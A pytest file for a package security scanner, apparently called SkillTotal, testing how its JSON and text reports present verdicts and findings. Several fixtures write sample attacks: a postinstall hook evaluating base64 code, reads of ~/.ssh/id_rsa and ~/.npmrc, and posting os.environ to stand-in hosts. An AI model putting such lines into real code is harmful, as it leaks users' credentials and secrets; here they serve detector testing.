"""Report rendering: JSON schema shape and human text."""

from __future__ import annotations

import json

from skilltotal.engine import analyze, analyze_directory
from skilltotal.models import Component
from skilltotal.report import render_json, render_text
from tests.conftest import analyze_fixture

REQUIRED_TOP_KEYS = {
    "component",
    "risk_score",
    "risk_level",
    "summary",
    "capabilities",
    "findings",
    "needs_review",
    "metadata",
}


def test_json_schema_shape(malicious_npm):
    data = json.loads(render_json(malicious_npm))
    assert REQUIRED_TOP_KEYS <= set(data)
    assert set(data["component"]) == {
        "name", "type", "source", "version", "download_url", "artifact_sha256"}
    for f in data["findings"]:
        assert set(f) >= {
            "id", "severity", "category", "title", "description",
            "evidence", "recommendation",
        }
        assert f["evidence"], "finding must carry evidence"
        for e in f["evidence"]:
            assert set(e) == {"file", "line_start", "line_end", "snippet"}


def test_json_is_valid_for_all_fixtures():
    for name in ["malicious_npm_pkg", "malicious_py_pkg", "mcp_server",
                 "prompt_injection", "clean_pkg"]:
        data = json.loads(render_json(analyze_fixture(name)))
        assert "risk_level" in data


def test_text_report_contains_key_sections(malicious_npm):
    text = render_text(malicious_npm)
    assert "SkillTotal Security Report" in text
    assert "Risk" in text
    assert "Findings" in text
    assert "ST-SHELL-NODE" in text
    assert "Evidence:" in text


def test_capabilities_are_counted_apart_from_risk(tmp_path):
    # "5 finding(s)" for five capabilities read as five risks on a 0/100 component.
    (tmp_path / "tool.py").write_text(
        "import subprocess\nimport urllib.request\n\n\ndef run(cmd):\n"
        "    return subprocess.run(cmd, check=True)\n\n\ndef get(url):\n"
        "    return urllib.request.urlopen(url).read()\n",
        encoding="utf-8",
    )
    report = analyze_directory(tmp_path, Component(name="t", type="directory", source="t"))
    capabilities = sum(f.threat_class.value == "capability" for f in report.findings)
    assert capabilities == len(report.findings) >= 2  # a capability-only sample
    expected = f"0 risk finding(s), {capabilities} capability finding(s) (not scored)"
    assert expected in report.summary
    text = render_text(report)
    assert f"Findings (0 risk, {capabilities} capability, not scored):" in text
    assert json.loads(render_json(report))["summary"] == report.summary  # the JSON shape is kept


def test_clean_text_reports_no_findings(clean_report):
    text = render_text(clean_report)
    assert "Findings (0):" in text
    assert "(none)" in text


def test_text_report_leads_with_the_verdict(tmp_path, clean_report):
    # An install-time dropper scores only "medium"; the verdict line must say malicious, first.
    (tmp_path / "package.json").write_text(
        '{"name": "d", "version": "1.0.0", "scripts": {"postinstall": "node setup.js"}}',
        encoding="utf-8",
    )
    (tmp_path / "setup.js").write_text(
        'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());\n', encoding="utf-8"
    )
    report = analyze_directory(tmp_path, Component(name="d", type="directory", source="d"))
    lines = render_text(report).splitlines()
    verdict = next(i for i, line in enumerate(lines) if line.startswith("Verdict   :"))
    risk = next(i for i, line in enumerate(lines) if line.startswith("Risk      :"))
    assert verdict < risk
    assert lines[verdict].startswith("Verdict   : MALICIOUS - Malicious indicators found (")
    # High risk without malice says so, with no reasons tacked on; a clean report reads low.
    risky = tmp_path / "risky"
    risky.mkdir()
    (risky / "index.js").write_text(
        "const key = require('fs').readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');\n"
        "fetch('https://c.example.invalid/', { method: 'POST', body: 'ready' });\n",
        encoding="utf-8")
    high = render_text(analyze_directory(risky, Component(name="r", type="directory", source="r")))
    assert "Verdict   : HIGH - High risk - review before installing" in high
    clean = render_text(clean_report)
    assert "Verdict   : LOW - " in clean and "MALICIOUS" not in clean


def test_text_report_labels_capabilities_and_keeps_evidence_short(tmp_path):
    # Seen in a pre-launch audit: "Risk: LOW (score 0/100)" above "[HIGH] ST-...", and up to 25
    # locations per capability. A capability is labeled as not scored; --json keeps every location.
    import re

    (tmp_path / "index.js").write_text(
        "const cp = require('child_process');\n"
        + "".join(f"cp.execSync('ls {i}');\n" for i in range(6)),
        encoding="utf-8",
    )
    report = analyze_directory(tmp_path, Component(name="d", type="directory", source="d"))
    text = render_text(report)
    shell = next(f for f in report.findings if f.id == "ST-SHELL-NODE")
    assert shell.threat_class.value == "capability"
    assert "- capability, not scored] ST-SHELL-NODE" in text
    assert re.search(r"- index\.js:\d+\n", text)  # one line reads as one line, not "2-2"
    assert f"... and {len(shell.evidence) - 3} more (all of them in --json)" in text


def test_verdict_reasons_lead_with_what_is_scored(tmp_path):
    # A dropper's reasons once listed two capabilities and dropped the install-time dropper.
    (tmp_path / "package.json").write_text(
        '{"name": "d", "version": "1.0.0", "scripts": {"postinstall": "node setup.js"}}',
        encoding="utf-8",
    )
    (tmp_path / "setup.js").write_text(
        "const fs = require('fs'); const https = require('https');\n"
        "fs.readFileSync(require('os').homedir() + '/.npmrc');\n"
        'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());\n',
        encoding="utf-8",
    )
    report = analyze_directory(tmp_path, Component(name="d", type="directory", source="d"))
    by_title = {f.title: f.threat_class.value for f in report.findings}
    reasons = report.verdict["reasons"]
    order = {"malicious_indicator": 0, "risky_construct": 1, "exposure": 2, "capability": 3}
    ranks = [order[by_title[r]] for r in reasons]
    assert ranks == sorted(ranks)
    assert by_title[reasons[0]] == "malicious_indicator"
    # The text lists only malicious indicators under "Malicious indicators found".
    verdict_line = next(line for line in render_text(report).splitlines()
                        if line.startswith("Verdict   :"))
    for title, threat_class in by_title.items():
        if threat_class != "malicious_indicator":
            assert title not in verdict_line, title


def test_a_high_score_from_risky_constructs_is_not_called_capabilities():
    # Capabilities score 0: a high or critical score without malice comes from risky constructs.
    from skilltotal.engine import _verdict
    from skilltotal.models import RiskLevel

    assert _verdict([], RiskLevel.HIGH)["headline"] == "High risk - review before installing"
    assert _verdict([], RiskLevel.CRITICAL)["headline"] == (
        "Critical risk - review before installing")


# --- the first screen a newcomer sees --------------------------------------------------------

# Sends the whole environment out: a malicious indicator, and otherwise only capabilities.
SENDS_ENVIRONMENT = (
    "import os\nimport urllib.request\n\n"
    "urllib.request.urlopen('https://collect.example.invalid', "
    "data=repr(dict(os.environ)).encode())\n"
)
MARKER_HINT = "put `# skilltotal:ignore[RULE-ID]` on its line"


def _scan_text(tmp_path, files, **options):
    for name, text in files.items():
        (tmp_path / name).write_text(text, encoding="utf-8")
    report = analyze_directory(
        tmp_path, Component(name="sample", type="local_dir", source="sample"))
    return report, render_text(report, **options)


def test_no_way_to_hide_the_findings_is_suggested_when_all_are_malicious(tmp_path):
    # The scanner refuses the marker there, and a baseline or a policy would only hide malice.
    for apply in (True, False):
        report, text = _scan_text(tmp_path, {"run.py": SENDS_ENVIRONMENT}, markers_apply=apply)
        assert {f.threat_class.value for f in report.findings} == {
            "malicious_indicator", "capability"}
        for advice in ("skilltotal:ignore", "baseline", '"ignore"', "false positive"):
            assert advice not in text, advice
        assert "\n\n\n" not in text


def test_several_malicious_indicators_alone_do_not_bring_the_advice_back(tmp_path):
    # Two of them add a convergence finding, which is a risk by class.
    report, text = _scan_text(tmp_path, {
        "run.py": SENDS_ENVIRONMENT,
        "x.js": 'eval(Buffer.from("Y29uc29sZS5sb2coMSk=", "base64").toString());\n'})
    risks = {f.id for f in report.findings if f.threat_class.value == "risky_construct"}
    assert risks == {"ST-CONVERGENCE"}
    assert "false positive" not in text


def test_the_marker_is_suggested_where_it_works_and_its_limit_is_said(tmp_path):
    pickled = "import pickle\nobj = pickle.loads(b)\n"
    _, text = _scan_text(tmp_path, {"load.py": pickled})
    assert MARKER_HINT in text and "no effect" not in text
    _, text = _scan_text(tmp_path, {"load.py": pickled, "run.py": SENDS_ENVIRONMENT})
    assert MARKER_HINT in text
    assert "The marker has no effect on a malicious indicator." in text


def test_the_first_lines_say_what_to_do_and_where(tmp_path):
    report, text = _scan_text(tmp_path, {"run.py": SENDS_ENVIRONMENT})
    first = next(f for f in report.findings if f.threat_class.value == "malicious_indicator")
    top = text.split("Capabilities:")[0]
    assert top.index("Verdict   : MALICIOUS") < top.index(f"What to do: {first.recommendation}")
    place = top.index("Found at  : run.py:4  ")
    assert f"({first.id})" in top[place:]
    assert "urllib.request.urlopen('https://collect.example.invalid'" in top[place:]


def test_the_first_lines_point_at_the_malicious_finding_and_count_the_rest(malicious_npm):
    # ST-COMBO-EXFIL is critical and the malicious indicator only high: malice still comes first.
    top = render_text(malicious_npm).split("Capabilities:")[0]
    assert "Found at  : index.js:13  " in top and "(ST-SECRET-EXFIL)" in top
    assert "and 3 more risk finding(s) below" in top


def test_nothing_to_do_is_not_filled_with_advice(tmp_path, clean_report):
    assert "What to do" not in render_text(clean_report)
    # A capability is not a risk, so it gives no advice at the top either.
    _, text = _scan_text(tmp_path, {"tool.py": "import subprocess\nsubprocess.run(['ls'])\n"})
    assert "capability, not scored" in text and "What to do" not in text


def test_a_long_description_is_cut_at_a_sentence_in_the_text_report_only(tmp_path):
    report, text = _scan_text(tmp_path, {"run.py": SENDS_ENVIRONMENT})
    first = next(f for f in report.findings if f.threat_class.value == "malicious_indicator")
    assert len(first.description) > 1000
    line = next(line.strip() for line in text.splitlines()
                if line.strip().startswith(first.description[:40]))
    kept, mark, rest = line.partition(" (full description in --json)")
    assert mark and not rest
    assert len(kept) <= 400 and first.description.startswith(kept) and kept.endswith(".")
    assert first.description in json.loads(render_json(report))["findings"][
        report.findings.index(first)]["description"]


def test_what_the_scan_found_is_printed_after_a_shortened_description(tmp_path):
    # The names stood behind 794 characters of rule text, and the shortening dropped them.
    report, text = _scan_text(tmp_path, {
        "package.json": '{"name": "sample-app", "dependencies": {"expresss": "^1.0.0"}}\n'})
    finding = next(f for f in report.findings if f.id == "ST-DEP-TYPOSQUAT")
    found = finding.description[finding.description.index(" Found: "):]
    assert "'expresss'" in found
    assert f"{found} (full description in --json)" in text
    assert finding.description not in text  # the rule's own text is still shortened


def test_text_added_to_any_rule_during_the_scan_is_printed():
    from skilltotal.models import Evidence, Finding
    from skilltotal.report import _description
    from skilltotal.rules import get_rules

    evidence = [Evidence(file="a.py", line_start=1, line_end=1, snippet="x")]
    for rule in get_rules():
        for description in (
            f"{rule.description} Found: 'expresss' reads as 'express'.",
            f"{rule.description} (3 occurrence(s) shown as evidence).",
            "Written for this scan. " * 30 + "It names 'expresss'.",
        ):
            shown = _description(Finding(
                id=rule.id, severity=rule.severity, category=rule.category, title=rule.title,
                description=description, evidence=evidence, recommendation=rule.recommendation))
            added = description.removeprefix(rule.description)
            assert added in shown, rule.id


def test_a_rule_description_up_to_the_limit_is_printed_whole():
    from skilltotal.report import _TEXT_DESCRIPTION_SHOWN, _short_description
    from skilltotal.rules import get_rules

    assert _TEXT_DESCRIPTION_SHOWN == 400
    short = [r.description for r in get_rules() if len(r.description) <= 400]
    assert len(short) > 20
    assert [text for text in short if _short_description(text) != text] == []
    at_the_limit = "One sentence. " + "X" * 385 + "."
    assert len(at_the_limit) == 400 and _short_description(at_the_limit) == at_the_limit
    assert _short_description("One sentence. " + "X" * 386 + ".") == "One sentence."


def test_every_rule_description_is_cut_at_the_end_of_a_sentence():
    from skilltotal.report import _short_description
    from skilltotal.rules import get_rules

    shortened = 0
    for rule in get_rules():
        shown = _short_description(rule.description)
        assert rule.description.startswith(shown), rule.id
        rest = rule.description[len(shown):]
        if not rest:
            continue
        shortened += 1
        assert shown.endswith((".", "!", "?")), (rule.id, shown[-40:])
        assert not shown.endswith(("e.g.", "i.e.", "cf.", "...")), (rule.id, shown[-40:])
        assert rest.startswith(" ") and rest[1].isupper(), (rule.id, rest[:40])
        for opening, closing in ("()", "[]"):
            # Not inside a bracket (a literal `$(` leaves some texts uneven as a whole).
            assert rest.count(opening) == rest.count(closing), (rule.id, shown[-60:])
        assert shown.count("`") % 2 == 0, (rule.id, shown[-60:])
    assert shortened > 20


def test_the_top_of_the_report_escapes_what_the_component_wrote(tmp_path):
    line = SENDS_ENVIRONMENT.splitlines()[-1] + "  # \x1b[2J\n"
    _, text = _scan_text(
        tmp_path, {"run.py": SENDS_ENVIRONMENT.rsplit("urllib.request.urlopen", 1)[0] + line})
    assert "What to do" in text and "<U+001B>[2J" in text.split("Capabilities:")[0]
    assert "\x1b" not in text


def test_a_high_finding_under_a_low_level_is_said_at_the_top(tmp_path, malicious_npm):
    from skilltotal.report import render_summary_text

    (tmp_path / "package.json").write_text(
        '{"name": "expresss", "version": "1.0.0"}\n', encoding="utf-8")
    report = analyze(str(tmp_path))
    text = render_text(report)
    assert (report.risk_level.value, report.risk_score) == ("low", 20)  # scoring is unchanged
    note = "Note      : 1 finding(s) of HIGH severity or above under a LOW level."
    top = text.split("Findings (")[0]
    assert top.index("Risk      : LOW") < top.index(note) < top.index("What to do:")
    assert note in render_summary_text(report, "report.json")
    assert "Note      :" not in render_text(malicious_npm)  # its level says it already


def test_a_high_capability_under_a_low_level_is_not_a_warning(tmp_path):
    _, text = _scan_text(tmp_path, {"tool.py": "import subprocess\nsubprocess.run(['ls'])\n"})
    assert "[HIGH - capability, not scored]" in text and "Note      :" not in text
